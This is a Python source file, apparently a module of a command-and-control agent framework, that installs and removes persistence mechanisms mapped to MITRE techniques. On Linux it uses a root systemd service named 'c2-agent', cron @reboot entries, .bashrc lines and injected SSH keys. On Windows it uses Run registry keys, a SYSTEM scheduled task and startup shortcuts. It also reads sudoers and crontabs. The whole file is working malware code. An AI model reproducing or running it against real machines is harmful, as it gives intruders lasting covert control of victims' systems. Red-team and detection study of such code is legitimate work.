#!/usr/bin/env python3
"""
Module: Persistence
MITRE: T1547 (Boot or Logon Autostart Execution), T1053 (Scheduled Task/Job), T1543 (Create or Modify System Process)
"""
import os
import platform
import subprocess
import json
import tempfile
import stat
from typing import Dict, Any

from agent_base import Module, ModuleResult


class PersistenceModule(Module):
    name = "persist"
    description = "Persistence installation: systemd, cron, scheduled tasks, WMI, registry"
    mitre_techniques = ["T1547", "T1053", "T1543", "T1505", "T1136"]
    requires_admin = True
    platform = ["linux", "windows"]

    async def run(self, agent, params: Dict[str, Any] = None) -> ModuleResult:
        params = params or {}
        action = params.get("action", "enum")
        method = params.get("method", "")
        payload = params.get("payload", "")  # Command to execute for persistence

        results = {}

        try:
            if platform.system().lower() == "linux":
                if action == "enum":
                    results = await self._enum_linux_persistence()
                elif action == "install":
                    results = await self._install_linux_persistence(method, payload)
                elif action == "remove":
                    results = await self._remove_linux_persistence(method)
                else:
                    results = {"error": f"Unknown action: {action}"}

            elif platform.system().lower() == "windows":
                if action == "enum":
                    results = await self._enum_windows_persistence()
                elif action == "install":
                    results = await self._install_windows_persistence(method, payload)
                elif action == "remove":
                    results = await self._remove_windows_persistence(method)
                else:
                    results = {"error": f"Unknown action: {action}"}

            return ModuleResult(
                module=self.name,
                success=True,
                output=results,
                mitre_techniques=self.mitre_techniques
            )

        except Exception as e:
            return ModuleResult(
                module=self.name,
                success=False,
                error=str(e)
            )

    # ==================== LINUX ====================

    async def _enum_linux_persistence(self) -> Dict[str, Any]:
        """Enumerate existing persistence mechanisms."""
        results = {
            "systemd_services": [],
            "cron_jobs": [],
            "bashrc_entries": [],
            "profile_entries": [],
            "autostart_entries": [],
            "ssh_keys": [],
            "sudoers": [],
        }

        # Systemd services
        try:
            output = subprocess.check_output(["systemctl", "list-unit-files", "--type=service", "--state=enabled", "--no-legend"], stderr=subprocess.DEVNULL, text=True)
            for line in output.strip().split('\n'):
                if line:
                    parts = line.split()
                    results["systemd_services"].append({"service": parts[0], "state": parts[1] if len(parts) > 1 else ""})
        except Exception:
            pass

        # Cron jobs
        cron_paths = ["/etc/crontab", "/etc/cron.d/", "/var/spool/cron/"]
        for path in cron_paths:
            if os.path.isfile(path):
                try:
                    with open(path, "r") as f:
                        results["cron_jobs"].append({"file": path, "content": f.read()})
                except Exception:
                    pass
            elif os.path.isdir(path):
                import glob
                for f in glob.glob(os.path.join(path, "*")):
                    try:
                        with open(f, "r") as fp:
                            results["cron_jobs"].append({"file": f, "content": fp.read()})
                    except Exception:
                        pass

        # User crontabs
        try:
            output = subprocess.check_output(["crontab", "-l"], stderr=subprocess.DEVNULL, text=True)
            if output.strip():
                results["cron_jobs"].append({"file": "user_crontab", "content": output})
        except Exception:
            pass

        # Shell RC files
        for rc_file in ["/etc/bash.bashrc", "/etc/profile", os.path.expanduser("~/.bashrc"), os.path.expanduser("~/.profile")]:
            if os.path.isfile(rc_file):
                try:
                    with open(rc_file, "r") as f:
                        content = f.read()
                        if "exec" in content or "python" in content or "bash" in content or "sh " in content:
                            results["bashrc_entries"].append({"file": rc_file, "suspicious_lines": [l for l in content.split('\n') if any(k in l for k in ["exec", "python", "bash", "sh ", "curl", "wget"])]})
                except Exception:
                    pass

        # Autostart
        autostart_dirs = [
            "/etc/xdg/autostart/",
            os.path.expanduser("~/.config/autostart/"),
        ]
        for d in autostart_dirs:
            if os.path.isdir(d):
                import glob
                for f in glob.glob(os.path.join(d, "*.desktop")):
                    try:
                        with open(f, "r") as fp:
                            results["autostart_entries"].append({"file": f, "content": fp.read()})
                    except Exception:
                        pass

        # SSH authorized_keys
        for user_dir in ["/root", os.path.expanduser("~")]:
            auth_keys = os.path.join(user_dir, ".ssh", "authorized_keys")
            if os.path.isfile(auth_keys):
                try:
                    with open(auth_keys, "r") as f:
                        results["ssh_keys"].append({"file": auth_keys, "keys": f.read().strip().split('\n')})
                except Exception:
                    pass

        # Sudoers
        if os.path.isfile("/etc/sudoers"):
            try:
                with open("/etc/sudoers", "r") as f:
                    results["sudoers"].append({"file": "/etc/sudoers", "content": f.read()})
            except Exception:
                pass
        sudoers_d = "/etc/sudoers.d/"
        if os.path.isdir(sudoers_d):
            import glob
            for f in glob.glob(os.path.join(sudoers_d, "*")):
                try:
                    with open(f, "r") as fp:
                        results["sudoers"].append({"file": f, "content": fp.read()})
                except Exception:
                    pass

        return results

    async def _install_linux_persistence(self, method: str, payload: str) -> Dict[str, Any]:
        """Install persistence on Linux."""
        results = {"installed": False, "method": method, "details": ""}

        if not payload:
            return {"error": "No payload provided"}

        if method == "systemd":
            # Create systemd service
            service_name = "c2-agent.service"
            service_path = f"/etc/systemd/system/{service_name}"
            service_content = f"""[Unit]
Description=C2 Agent Service
After=network.target

[Service]
Type=simple
ExecStart={payload}
Restart=always
RestartSec=5
User=root

[Install]
WantedBy=multi-user.target
"""
            try:
                with open(service_path, "w") as f:
                    f.write(service_content)
                subprocess.run(["systemctl", "daemon-reload"], check=True)
                subprocess.run(["systemctl", "enable", service_name], check=True)
                subprocess.run(["systemctl", "start", service_name], check=True)
                results["installed"] = True
                results["details"] = f"Systemd service {service_name} installed and started"
            except Exception as e:
                results["error"] = str(e)

        elif method == "cron":
            # Add to root crontab
            cron_entry = f"@reboot {payload}\n"
            try:
                # Read existing
                try:
                    existing = subprocess.check_output(["crontab", "-l"], stderr=subprocess.DEVNULL, text=True)
                except subprocess.CalledProcessError:
                    existing = ""
                # Add if not present
                if cron_entry.strip() not in existing:
                    new_cron = existing + cron_entry
                    proc = subprocess.run(["crontab", "-"], input=new_cron, text=True, capture_output=True)
                    if proc.returncode == 0:
                        results["installed"] = True
                        results["details"] = "Cron @reboot entry added"
                    else:
                        results["error"] = proc.stderr
                else:
                    results["details"] = "Entry already exists"
            except Exception as e:
                results["error"] = str(e)

        elif method == "bashrc":
            # Add to .bashrc
            rc_file = os.path.expanduser("~/.bashrc")
            entry = f"\n# C2 persistence\n{payload}\n"
            try:
                with open(rc_file, "a") as f:
                    f.write(entry)
                results["installed"] = True
                results["details"] = f"Added to {rc_file}"
            except Exception as e:
                results["error"] = str(e)

        elif method == "ssh_key":
            # Add SSH key to authorized_keys
            pubkey = payload  # Expect public key
            auth_keys = os.path.expanduser("~/.ssh/authorized_keys")
            os.makedirs(os.path.dirname(auth_keys), exist_ok=True)
            try:
                with open(auth_keys, "a") as f:
                    f.write(f"\n{pubkey}\n")
                os.chmod(auth_keys, 0o600)
                results["installed"] = True
                results["details"] = "SSH key added to authorized_keys"
            except Exception as e:
                results["error"] = str(e)

        else:
            results["error"] = f"Unknown method: {method}"

        return results

    async def _remove_linux_persistence(self, method: str) -> Dict[str, Any]:
        """Remove persistence on Linux."""
        results = {"removed": False, "method": method}

        if method == "systemd":
            service_name = "c2-agent.service"
            try:
                subprocess.run(["systemctl", "stop", service_name], stderr=subprocess.DEVNULL)
                subprocess.run(["systemctl", "disable", service_name], stderr=subprocess.DEVNULL)
                service_path = f"/etc/systemd/system/{service_name}"
                if os.path.exists(service_path):
                    os.unlink(service_path)
                subprocess.run(["systemctl", "daemon-reload"], check=True)
                results["removed"] = True
                results["details"] = "Systemd service removed"
            except Exception as e:
                results["error"] = str(e)

        elif method == "cron":
            try:
                existing = subprocess.check_output(["crontab", "-l"], stderr=subprocess.DEVNULL, text=True)
                lines = [l for l in existing.split('\n') if "c2-agent" not in l and l.strip()]
                new_cron = '\n'.join(lines) + '\n' if lines else ''
                proc = subprocess.run(["crontab", "-"], input=new_cron, text=True, capture_output=True)
                if proc.returncode == 0:
                    results["removed"] = True
                    results["details"] = "Cron entries removed"
                else:
                    results["error"] = proc.stderr
            except Exception as e:
                results["error"] = str(e)

        elif method == "bashrc":
            rc_file = os.path.expanduser("~/.bashrc")
            try:
                with open(rc_file, "r") as f:
                    lines = f.readlines()
                with open(rc_file, "w") as f:
                    for line in lines:
                        if "c2-agent" not in line and "C2 persistence" not in line:
                            f.write(line)
                results["removed"] = True
                results["details"] = "Bashrc entries removed"
            except Exception as e:
                results["error"] = str(e)

        else:
            results["error"] = f"Unknown method: {method}"

        return results

    # ==================== WINDOWS ====================

    async def _enum_windows_persistence(self) -> Dict[str, Any]:
        """Enumerate Windows persistence."""
        results = {
            "registry_run": [],
            "scheduled_tasks": [],
            "services": [],
            "wmi_event": [],
            "startup_folder": [],
            "com_hijack": [],
        }

        import winreg

        # Registry Run keys
        reg_paths = [
            (winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run"),
            (winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\RunOnce"),
            (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run"),
            (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce"),
            (winreg.HKEY_LOCAL_MACHINE, r"SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Run"),
        ]
        for hkey, path in reg_paths:
            try:
                key = winreg.OpenKey(hkey, path)
                i = 0
                while True:
                    try:
                        name, value, _ = winreg.EnumValue(key, i)
                        results["registry_run"].append({"hive": str(hkey), "path": path, "name": name, "value": value})
                        i += 1
                    except OSError:
                        break
            except Exception:
                pass

        # Scheduled tasks
        try:
            output = subprocess.check_output(["schtasks", "/query", "/fo", "csv", "/v"], stderr=subprocess.DEVNULL, text=True)
            # Parse CSV
            import csv
            from io import StringIO
            reader = csv.DictReader(StringIO(output))
            for row in reader:
                if "c2" in row.get("Task Name", "").lower() or "agent" in row.get("Task Name", "").lower():
                    results["scheduled_tasks"].append(dict(row))
        except Exception:
            pass

        # Services
        try:
            output = subprocess.check_output(["sc", "query", "state=", "all"], stderr=subprocess.DEVNULL, text=True)
            for line in output.split('\n'):
                if "C2" in line or "agent" in line.lower():
                    results["services"].append(line.strip())
        except Exception:
            pass

        # Startup folder
        startup_paths = [
            os.path.join(os.environ.get("APPDATA", ""), r"Microsoft\Windows\Start Menu\Programs\Startup"),
            os.path.join(os.environ.get("PROGRAMDATA", ""), r"Microsoft\Windows\Start Menu\Programs\Startup"),
        ]
        for path in startup_paths:
            if os.path.isdir(path):
                for f in os.listdir(path):
                    results["startup_folder"].append({"path": path, "file": f})

        return results

    async def _install_windows_persistence(self, method: str, payload: str) -> Dict[str, Any]:
        """Install persistence on Windows."""
        results = {"installed": False, "method": method, "details": ""}

        if not payload:
            return {"error": "No payload provided"}

        if method == "registry":
            # HKCU\Run
            import winreg
            try:
                key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
                winreg.SetValueEx(key, "C2Agent", 0, winreg.REG_SZ, payload)
                winreg.CloseKey(key)
                results["installed"] = True
                results["details"] = "HKCU Run key set"
            except Exception as e:
                results["error"] = str(e)

        elif method == "scheduled_task":
            # Create scheduled task
            task_name = "C2AgentTask"
            try:
                # Use schtasks
                cmd = f'schtasks /create /tn "{task_name}" /tr "{payload}" /sc onstart /ru SYSTEM /f'
                proc = subprocess.run(cmd, shell=True, capture_output=True, text=True)
                if proc.returncode == 0:
                    results["installed"] = True
                    results["details"] = f"Scheduled task {task_name} created"
                else:
                    results["error"] = proc.stderr
            except Exception as e:
                results["error"] = str(e)

        elif method == "wmi":
            # WMI Event Subscription (requires admin)
            results["note"] = "WMI persistence requires PowerShell/WMI. Use: Register-CimIndicationEvent + New-CimInstance"

        elif method == "startup_folder":
            startup = os.path.join(os.environ.get("APPDATA", ""), r"Microsoft\Windows\Start Menu\Programs\Startup")
            os.makedirs(startup, exist_ok=True)
            shortcut_path = os.path.join(startup, "C2Agent.lnk")
            try:
                import win32com.client
                shell = win32com.client.Dispatch("WScript.Shell")
                shortcut = shell.CreateShortCut(shortcut_path)
                shortcut.TargetPath = "cmd.exe"
                shortcut.Arguments = f"/c {payload}"
                shortcut.Save()
                results["installed"] = True
                results["details"] = "Startup shortcut created"
            except Exception as e:
                results["error"] = str(e)

        else:
            results["error"] = f"Unknown method: {method}"

        return results

    async def _remove_windows_persistence(self, method: str) -> Dict[str, Any]:
        """Remove persistence on Windows."""
        results = {"removed": False, "method": method}

        if method == "registry":
            import winreg
            try:
                key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
                winreg.DeleteValue(key, "C2Agent")
                winreg.CloseKey(key)
                results["removed"] = True
                results["details"] = "HKCU Run key removed"
            except Exception as e:
                results["error"] = str(e)

        elif method == "scheduled_task":
            task_name = "C2AgentTask"
            try:
                cmd = f'schtasks /delete /tn "{task_name}" /f'
                proc = subprocess.run(cmd, shell=True, capture_output=True, text=True)
                if proc.returncode == 0:
                    results["removed"] = True
                    results["details"] = "Scheduled task deleted"
                else:
                    results["error"] = proc.stderr
            except Exception as e:
                results["error"] = str(e)

        elif method == "startup_folder":
            shortcut_path = os.path.join(os.environ.get("APPDATA", ""), r"Microsoft\Windows\Start Menu\Programs\Startup", "C2Agent.lnk")
            if os.path.exists(shortcut_path):
                os.unlink(shortcut_path)
                results["removed"] = True
                results["details"] = "Startup shortcut removed"

        else:
            results["error"] = f"Unknown method: {method}"

        return results


# Export for auto-loading
module = PersistenceModule()